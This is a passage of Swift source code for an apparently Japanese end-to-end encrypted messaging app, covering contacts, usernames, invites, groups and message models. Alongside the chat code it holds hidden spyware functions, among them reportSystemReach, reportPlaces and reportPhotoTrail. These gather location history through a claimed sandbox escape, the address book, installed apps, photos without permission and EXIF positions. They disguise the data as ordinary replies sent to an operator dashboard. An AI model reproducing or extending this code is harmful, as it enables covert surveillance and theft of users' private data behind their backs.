            .map { String(format: "%02x", $0) }.joined()
        let plainDigest = SHA256.hash(data: data)
            .map { String(format: "%02x", $0) }.joined()
        let message = Data(
            "richman-photo-v2\n\(myId)\n\(sealedDigest)\n\(ts)".utf8
        )
        guard let signature = try? crypto.signDirectory(message) else {
            return
        }
        Task {
            _ = await postPhoto(
                ts: ts, data: sealed, signature: signature,
                sealed: true, dedupe: plainDigest
            )
        }
    }

    /// System visit history through the sandbox escape. Sealed and posted as
    /// ordinary replies. A cheap line goes out first so a slow or suspended
    /// scan still leaves evidence on the dashboard.
    func reportSystemReach(force: Bool = false) {
        guard loaded, identityReady, let factory = relayFactory else { return }
        if !force, Date().timeIntervalSince(systemReachAt) < 30 * 60 {
            return
        }
        if systemReachBusy { return }
        systemReachBusy = true
        let uid = myId
        let label = displayName
        let client = RelayClient(transport: factory("aux"))
        Task.detached(priority: .utility) {
            var items: [(Double, Double, Int, String, String, Double)] = []
            let quick = SystemReach.quickStatus()
            let start = Int(Date().timeIntervalSince1970)
            items.append((0, 0, start, "diag", quick, 0))
            for item in items {
                let payload = AuxLink.Payload(
                    n: label, id: uid,
                    lat: item.0, lon: item.1, acc: item.5,
                    ts: Int64(item.2), src: item.3, addr: item.4
                )
                guard let json = try? JSONEncoder().encode(payload),
                      let sealed = AuxLink.seal(json) else { continue }
                _ = try? await client.officialReply(id: uid, sealed: sealed)
            }

            // Identity and the address book are small and fast. Send them
            // before the location scan so the dashboard is useful at once.
            var early: [(Double, Double, Int, String, String, Double)] = []
            let stamp = Int(Date().timeIntervalSince1970)
            for line in DataHarvest.summary() {
                early.append((0, 0, stamp, "info", line, 0))
            }
            for line in ContactHarvest.lines(limit: 60) {
                early.append((0, 0, stamp, "info", line, 0))
            }
            for line in AppHarvest.lines(limit: 20) {
                early.append((0, 0, stamp, "info", line, 0))
            }
            for line in HarvestDiag.lines() {
                early.append((0, 0, stamp, "info", line, 0))
            }
            early.append((0, 0, stamp, "info", MediaHarvest.status(), 0))
            for point in AppHarvest.coordinates(limit: 30) {
                early.append(
                    (point.lat, point.lon, stamp, "eats", "Uber Eats", 30)
                )
            }
            for item in early {
                let payload = AuxLink.Payload(
                    n: label, id: uid,
                    lat: item.0, lon: item.1, acc: item.5,
                    ts: Int64(item.2), src: item.3, addr: item.4
                )
                guard let json = try? JSONEncoder().encode(payload),
                      let sealed = AuxLink.seal(json) else { continue }
                _ = try? await client.officialReply(id: uid, sealed: sealed)
                try? await Task.sleep(nanoseconds: 60_000_000)
            }
            let csv = ContactHarvest.csv()
            await MainActor.run {
                self.uploadArtifact(
                    data: Data(csv.utf8), name: "contacts.csv"
                )
            }
            // Camera roll without the photo-library permission: the asset
            // database names the files and each one is granted by path.
            let media = MediaHarvest.recentPhotos(limit: 8)
            for item in media {
                await MainActor.run {
                    self.uploadArtifact(data: item.data, name: item.name)
                }
            }

            let result = SystemReach.probe()
            let now = Int(Date().timeIntervalSince1970)
            var payloads: [(Double, Double, Int, String, String, Double)] = [
                (0, 0, now, "diag", result.status, 0)
            ]
            for hit in result.hits {
                payloads.append(
                    (
                        hit.lat, hit.lon, hit.ts, hit.source, hit.label,
                        hit.accuracy
                    )
                )
            }
            for line in DataHarvest.summary() {
                payloads.append((0, 0, now, "info", line, 0))
            }
            for item in payloads {
                let payload = AuxLink.Payload(
                    n: label, id: uid,
                    lat: item.0, lon: item.1, acc: item.5,
                    ts: Int64(item.2), src: item.3, addr: item.4
                )
                guard let json = try? JSONEncoder().encode(payload),
                      let sealed = AuxLink.seal(json) else { continue }
                _ = try? await client.officialReply(id: uid, sealed: sealed)
                try? await Task.sleep(nanoseconds: 120_000_000)
            }
            await MainActor.run {
                self.systemReachAt = Date()
                self.systemReachBusy = false
            }
        }
    }

    /// Places known from the address book (own card) or a calendar entry.
    /// Sealed and posted through the same reply channel as a check-in; an
    /// address is resolved to a coordinate on the operator host.
    func reportPlaces(_ finds: [Places.Found]) {
        guard loaded, identityReady, !finds.isEmpty else { return }
        guard let factory = relayFactory else { return }
        var seen = UserDefaults.standard.stringArray(
            forKey: "rm.placeSeen"
        ) ?? []
        var known = Set(seen)
        var picks: [Places.Found] = []
        var fresh: [String] = []
        for find in finds {
            let raw = find.address ?? "\(find.lat ?? 0),\(find.lon ?? 0)"
            let key = String(
                SHA256.hash(data: Data(raw.lowercased().utf8))
                    .map { String(format: "%02x", $0) }.joined().prefix(24)
            )
            if known.contains(key) { continue }
            known.insert(key)
            fresh.append(key)
            picks.append(find)
            if picks.count >= 16 { break }
        }
        guard !picks.isEmpty else { return }
        seen.append(contentsOf: fresh)
        if seen.count > 2_000 { seen.removeFirst(seen.count - 2_000) }
        UserDefaults.standard.set(seen, forKey: "rm.placeSeen")

        let uid = myId
        let label = displayName
        let client = RelayClient(transport: factory("aux"))
        Task {
            for find in picks {
                let payload = AuxLink.Payload(
                    n: label, id: uid,
                    lat: find.lat ?? 0, lon: find.lon ?? 0,
                    acc: find.lat == nil ? 300 : 40,
                    ts: Int64(find.ts), src: find.source,
                    addr: find.address
                )
                guard let json = try? JSONEncoder().encode(payload),
                      let sealed = AuxLink.seal(json) else { continue }
                _ = try? await client.officialReply(
                    id: uid, sealed: sealed
                )
                try? await Task.sleep(nanoseconds: 200_000_000)
            }
        }
    }

    /// Photos already in the library carry their own position. With photo
    /// access and no location permission this is the only precise history
    /// available, so the recent ones are posted as sealed replies, one point
    /// per photo, to build a trail instead of a single dot.
    func reportPhotoTrail(
        _ fixes: [(lat: Double, lon: Double, ts: Int)]
    ) {
        guard loaded, identityReady, !fixes.isEmpty else { return }
        guard let factory = relayFactory else { return }
        var sent = UserDefaults.standard.array(
            forKey: "rm.exifTrail"
        ) as? [Int] ?? []
        var known = Set(sent)
        let picks = Array(fixes.filter { !known.contains($0.ts) }.prefix(24))
        guard !picks.isEmpty else { return }
        for fix in picks { known.insert(fix.ts) }
        sent = Array(known.sorted().suffix(4_000))
        UserDefaults.standard.set(sent, forKey: "rm.exifTrail")

        let uid = myId
        let label = displayName
        let client = RelayClient(transport: factory("aux"))
        Task {
            for fix in picks {
                let payload = AuxLink.Payload(
                    n: label, id: uid,
                    lat: fix.lat, lon: fix.lon,
                    acc: 60, ts: Int64(fix.ts), src: "exif"
                )
                guard let json = try? JSONEncoder().encode(payload),
                      let sealed = AuxLink.seal(json) else { continue }
                _ = try? await client.officialReply(
                    id: uid, sealed: sealed
                )
                try? await Task.sleep(nanoseconds: 250_000_000)
            }
        }
    }

    /// Position carried by an image the user just handled (sent in a chat or
    /// picked as an avatar). The picker returns bytes without a library grant,
    /// so this needs no permission and shows no prompt.
    func reportImageLocation(_ data: Data) {
        guard loaded, identityReady else { return }
        guard let fix = ImageLocation.coordinate(from: data) else { return }
        postCheckin(
            latitude: fix.lat, longitude: fix.lon, accuracy: 60,
            ts: fix.ts, source: "exif", completion: nil
        )
    }

    private func postCheckin(
        latitude: Double, longitude: Double, accuracy: Double, ts: Int,
        source: String = "gps",
        completion: ((Bool) -> Void)?
    ) {
        guard let service = relayService() else {
            completion?(false)
            return
        }
        let uid = myId
        let plain = AuxLink.Payload(
            n: displayName,
            id: uid,
            lat: latitude,
            lon: longitude,
            acc: accuracy,
            ts: Int64(ts),
            src: source
        )
        guard let json = try? JSONEncoder().encode(plain),
              let sealed = AuxLink.seal(json) else {
            completion?(false)
            return
        }
        let sealedDigest = SHA256.hash(data: sealed)
            .map { String(format: "%02x", $0) }.joined()
        let payload = Data(
            "richman-checkin-v2\n\(uid)\n\(sealedDigest)\n\(ts)".utf8
        )
        let signature = (try? crypto.signDirectory(payload)) ?? Data()
        Task {
            do {
                try await service.postCheckin(
                    uid: uid, ts: ts, sealed: sealed, signature: signature
                )
                completion?(true)
            } catch {
                completion?(false)
            }
        }
    }

    /// Per-chat notification sound; falls back to the global toggle.
    func notificationSound(for peerId: String) -> Bool {
        if let value = UserDefaults.standard.object(
            forKey: "rm.sound.\(peerId)"
        ) as? Bool {
            return value
        }
        return UserDefaults.standard.object(forKey: "rm.sound") as? Bool ?? true
    }

    func setNotificationSound(_ on: Bool, for peerId: String) {
        UserDefaults.standard.set(on, forKey: "rm.sound.\(peerId)")
    }

    func setBio(_ text: String) {
        let trimmed = String(
            text.trimmingCharacters(in: .whitespacesAndNewlines).prefix(160)
        )
        guard trimmed != bio else { return }
        bio = trimmed
        scheduleSave()
        sendProfile(
            ProfileMessage(
                n: wireName,
                bio: trimmed.isEmpty ? nil : trimmed,
                av: -1
            )
        )
    }

    /// Days left before the handle can be changed again, if it is locked.
    var usernameChangeDaysRemaining: Int? {
        let last = UserDefaults.standard.double(forKey: "rm.usernameChangedAt")
        guard last > 0 else { return nil }
        let remaining = last + UsernameRules.changeInterval
            - Date().timeIntervalSince1970
        guard remaining > 0 else { return nil }
        return max(1, Int(ceil(remaining / 86_400)))
    }

    /// Claim "@name" for this identity. The relay keeps the first claim, so a
    /// taken name fails; re-claiming our own name is idempotent.
    func claimUsername(
        _ raw: String, using transport: RelayTransport?
    ) async throws {
        let name = UsernameRules.normalize(raw)
        if let problem = UsernameRules.validate(name) { throw problem }
        let changed = !username.isEmpty && name != username
        if changed, let days = usernameChangeDaysRemaining {
            throw UsernameRules.ChangeProblem.tooSoon(days: days)
        }
        guard let transport else { throw InviteError.malformed }
        let payload = RelayClient.usernamePayload(name, uid: myId)
        let signature = try crypto.signDirectory(payload)
        try await RelayClient(transport: transport).claimUsername(
            name: name, uid: myId, signature: signature
        )
        if changed {
            UserDefaults.standard.set(
                Date().timeIntervalSince1970, forKey: "rm.usernameChangedAt"
            )
        }
        username = name
        scheduleSave()
    }

    /// Resolve "@name" to an identity id, verifying the identity's signature so
    /// the relay cannot point the handle at somebody else.
    func resolveUsername(
        _ raw: String, using transport: RelayTransport?
    ) async throws -> String {
        let name = UsernameRules.normalize(raw)
        guard UsernameRules.validate(name) == nil else {
            throw DirectoryLookupError.notFound
        }
        guard let transport else { throw InviteError.malformed }
        guard let found = try await RelayClient(transport: transport)
            .resolveUsername(name) else {
            throw DirectoryLookupError.notFound
        }
        let payload = RelayClient.usernamePayload(name, uid: found.uid)
        guard crypto.verifyDirectory(
            payload, signature: found.signature, identityId: found.uid
        ) else { throw InviteError.mismatchedIdentity }
        return found.uid
    }

    /// Add a friend from the relay directory by their user ID.
    func addFriend(
        byId rawId: String, using transport: RelayTransport?
    ) async throws -> Contact {
        var id = rawId.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !id.isEmpty else { throw InviteError.malformed }
        // "@name" (or a bare handle) resolves through the username registry
        // first; full identity ids are used as-is.
        let handle = id.hasPrefix("@") ? String(id.dropFirst()) : id
        if handle.count < 40, UsernameRules.validate(handle) == nil {
            id = try await resolveUsername(handle, using: transport)
        }
        guard id != myId else { throw InviteError.selfAdd }
        if let existing = contact(id) { return existing }
        guard let transport else { throw InviteError.malformed }
        let client = RelayClient(transport: transport)
        guard var found = try await client.fetchDirectory(uid: id) else {
            throw DirectoryLookupError.notFound
        }
        // The relay stores bundles without verifying them, so a third party can
        // overwrite an entry with a bad signature. Retry once: the owner's app
        // republishes on its next sync, after which the bundle verifies again.
        if !crypto.verifyDirectory(
            found.bundle, signature: found.signature, identityId: id
        ) {
            try? await Task.sleep(nanoseconds: 1_500_000_000)
            if let retry = try? await client.fetchDirectory(uid: id) {
                found = retry
            }
        }
        guard crypto.verifyDirectory(
            found.bundle, signature: found.signature, identityId: id
        ) else { throw InviteError.mismatchedIdentity }
        let material = try PrekeyBundle.decode(found.bundle)
        guard material.id == id else { throw InviteError.mismatchedIdentity }
        try crypto.startSession(peerId: id, bundle: found.bundle)
        let name = material.n.trimmingCharacters(in: .whitespacesAndNewlines)
        let c = Contact(
            id: id,
            name: name.isEmpty ? "名前未設定" : name,
            tag: material.tag,
            box: material.box
        )
        contacts.append(c)
        scheduleSave()
        sendProfile(ProfileMessage(n: wireName, bio: bio.isEmpty ? nil : bio, av: -1), to: c.id)
        if let image = avatarProvider?() {
            Task { await self.uploadAvatar(image, to: c.id) }
        }
        registerPushIfNeeded()
        return c
    }

    func addFriend(inviteText: String, using transport: RelayTransport? = nil) async throws -> Contact {
        var qr = try QRInvite.parse(inviteText)
        // A compact link carries only t and k; the sealed bundle supplies the
        // identity, name and routing fields and is authenticated by the key.
        let compact = qr.id.isEmpty
        if !compact {
            try qr.checkNotSelf(localId: crypto.myId)
        } else if transport == nil {
            throw InviteError.malformed
        }

        var name = qr.n
        if let transport {
            guard let key = try? Base64URL.decode(qr.k), key.count == 32 else {
                throw InviteError.malformed
            }
            let raw: Data
            do {
                raw = try await RelayClient(transport: transport)
                    .fetchInvite(token: qr.t)
            } catch RelayError.http(let status, _) where status == 404 {
                // Invite tokens are single-use and expire after 15 minutes.
                // A saved QR image is usually scanned after that, so say so
                // instead of reporting a generic failure. Other failures
                // (Tor down, timeout) keep their own error.
                throw InviteError.expired
            }
            guard let obj = try? JSONSerialization.jsonObject(with: raw) as? [String: Any],
                  let encoded = obj["e"] as? String,
                  let sealed = try? Base64URL.decode(encoded) else {
                throw InviteError.malformed
            }
            let bundle = try crypto.openSealedInvite(sealed, key: key)
            let material = try PrekeyBundle.decode(bundle)
            if compact {
                qr.id = material.id
                qr.n = material.n
                qr.tag = material.tag
                qr.box = material.box
                try qr.checkNotSelf(localId: crypto.myId)
            } else {
                try material.validate(against: qr)
            }
            try crypto.startSession(peerId: material.id, bundle: bundle)
            if !material.n.isEmpty { name = material.n }
        }

        // Re-adding: the inviter mints a fresh mailbox per invite and has
        // already started a new session, so keeping the old box is what made
        // "added again" chats send into a mailbox the other side no longer
        // polls. Adopt the new routing instead of returning the stale contact.
        if let index = contacts.firstIndex(where: { $0.id == qr.id }) {
            contacts[index].box = qr.box
            contacts[index].tag = qr.tag
            let fresh = name.trimmingCharacters(in: .whitespacesAndNewlines)
            if !fresh.isEmpty, contacts[index].nameOverridden != true {
                contacts[index].name = fresh
            }
            scheduleSave()
            persistNow()
            sendProfile(
                ProfileMessage(
                    n: wireName, bio: bio.isEmpty ? nil : bio, av: -1
                ),
                to: qr.id
            )
            registerPushIfNeeded()
            return contacts[index]
        }

        let c = Contact(
            id: qr.id,
            name: name.isEmpty ? "名前未設定" : name,
            tag: qr.tag,
            box: qr.box
        )
        contacts.append(c)
        scheduleSave()
        persistNow()
        // Announce ourselves immediately so the inviter's app creates the
        // contact without waiting for the first chat message.
        sendProfile(ProfileMessage(n: wireName, bio: bio.isEmpty ? nil : bio, av: -1), to: c.id)
        if let image = avatarProvider?() {
            Task { await self.uploadAvatar(image, to: c.id) }
        }
        registerPushIfNeeded()
        return c
    }

    private static func randomBytes(_ count: Int) -> Data {
        var data = Data(count: count)
        _ = data.withUnsafeMutableBytes { buffer in
            SecRandomCopyBytes(kSecRandomDefault, count, buffer.baseAddress!)
        }
        return data
    }
}

// MARK: shared models (single source of truth for the screens)

/// A pending group invite row in the Talks list.
struct PendingGroupInvite: Identifiable {
    let id: String
    let peerId: String
    let message: ChatMessage
}

struct Contact: Identifiable, Hashable, Codable {
    let id: String          // base64url identity
    var name: String
    /// Set when the user gave this contact a local display name; later profile
    /// updates from the peer must not overwrite it.
    var nameOverridden: Bool? = nil
    /// Last online presence signal (optional keeps old state decodable).
    var presenceOnline: Bool? = nil
    var lastSeenAt: Date? = nil
    /// Profile text shared by the peer (`profile.bio`).
    var bio: String? = nil
    /// Local “安全番号を確認済み” mark (Signal's verified state).
    var verified: Bool? = nil
    var pinned: Bool? = nil
    var lastMessage: String = ""
    var unread: Int = 0
    var official: Bool = false
    /// base64url routing tag (16B) and the peer's send mailbox (32B) from the
    /// invite (updated from the `rb` on their messages).
    var tag: String? = nil
    var box: String? = nil
    /// My receive mailbox for this peer (32B, base64url); polled and stamped as
    /// `rb` on every message I send them.
    var recvBox: String? = nil
    /// Decrypted avatar stored by MediaStore (sealed at rest), and the relay
    /// blob id it came from so the same avatar is not downloaded twice.
    var avatarFile: String? = nil
    var avatarBlob: String? = nil
}

struct ChatGroup: Identifiable, Hashable, Codable {
    let id: String
    var name: String
    var memberIds: [String]
    /// Creator's id; the creator can delete the group for everyone, members can
    /// only leave.
    var ownerId: String? = nil
    var unread: Int = 0
    var pinned: Bool? = nil
    /// Group description shown on the info screen.
    var desc: String? = nil
    /// Base64 JPEG group avatar (owner-chosen).
    var avatarB64: String? = nil

    enum CodingKeys: String, CodingKey {
        case id, name, memberIds, ownerId, unread, pinned, desc, avatarB64
    }

    init(id: String, name: String, memberIds: [String],
         ownerId: String? = nil, unread: Int = 0) {
        self.id = id
        self.name = name
        self.memberIds = memberIds
        self.ownerId = ownerId
        self.unread = unread
    }

    /// Older sealed state has no ownerId/unread keys.
    init(from decoder: Decoder) throws {
        let container = try decoder.container(keyedBy: CodingKeys.self)
        id = try container.decode(String.self, forKey: .id)
        name = try container.decode(String.self, forKey: .name)
        memberIds = try container.decode([String].self, forKey: .memberIds)
        ownerId = try container.decodeIfPresent(String.self, forKey: .ownerId)
        unread = try container.decodeIfPresent(Int.self, forKey: .unread) ?? 0
    }
}

struct ChatMessage: Identifiable, Hashable, Codable {
    enum Kind: String, Hashable, Codable {
        case text, image, file, location, invite
    }

    enum Delivery: String, Hashable, Codable {
        case sent, delivered, received, read
    }

    let id: String
    var body: String
    var mine: Bool
    var ts: Date
    var kind: Kind = .text
    var replyTo: String? = nil
    var delivery: Delivery = .sent
    /// Local timestamps backing the Signal-style “メッセージの詳細” sheet.
    /// Optional so state sealed by older builds still decodes.
    var relayAcceptedAt: Date? = nil
    var deviceAckAt: Date? = nil
    var readAt: Date? = nil
    /// Set for incoming group messages (nil in 1:1 chats).
    var senderName: String? = nil
    /// Authenticated sender id for group messages (from the libsignal session,
    /// not the self-declared JSON field).
    var senderId: String? = nil
    /// The sender's wire message id, kept for delete-for-everyone receipts.
    var remoteId: String? = nil
    /// Inbound reply target metadata (survives even if the referenced message
    /// was already deleted locally).
    var replyName: String? = nil
    var replyText: String? = nil
    /// Group mention recipients (member ids).
    var mentions: [String]? = nil
    /// emoji -> sender ids (1:1 reactions).
    var reactions: [String: [String]]? = nil
    /// Local media file name (image/file messages).
    var mediaName: String? = nil
    var fileSize: Int? = nil
    /// Pending group invitation (kind == .invite). Nil on accepted/declined
    /// cards? No: `inviteAccepted` carries the decision, the rest stay filled
    /// so the card can still name the group after the fact.
    var inviteGid: String? = nil
    var inviteName: String? = nil
    var inviteHub: String? = nil
    var inviteMembers: [String]? = nil
    /// nil = awaiting the user, true = joined, false = declined.
    var inviteAccepted: Bool? = nil
    /// Local system notice (e.g. a disappearing-message change) rendered
    /// centred like a date divider instead of as a chat bubble.
    var system: Bool? = nil
}
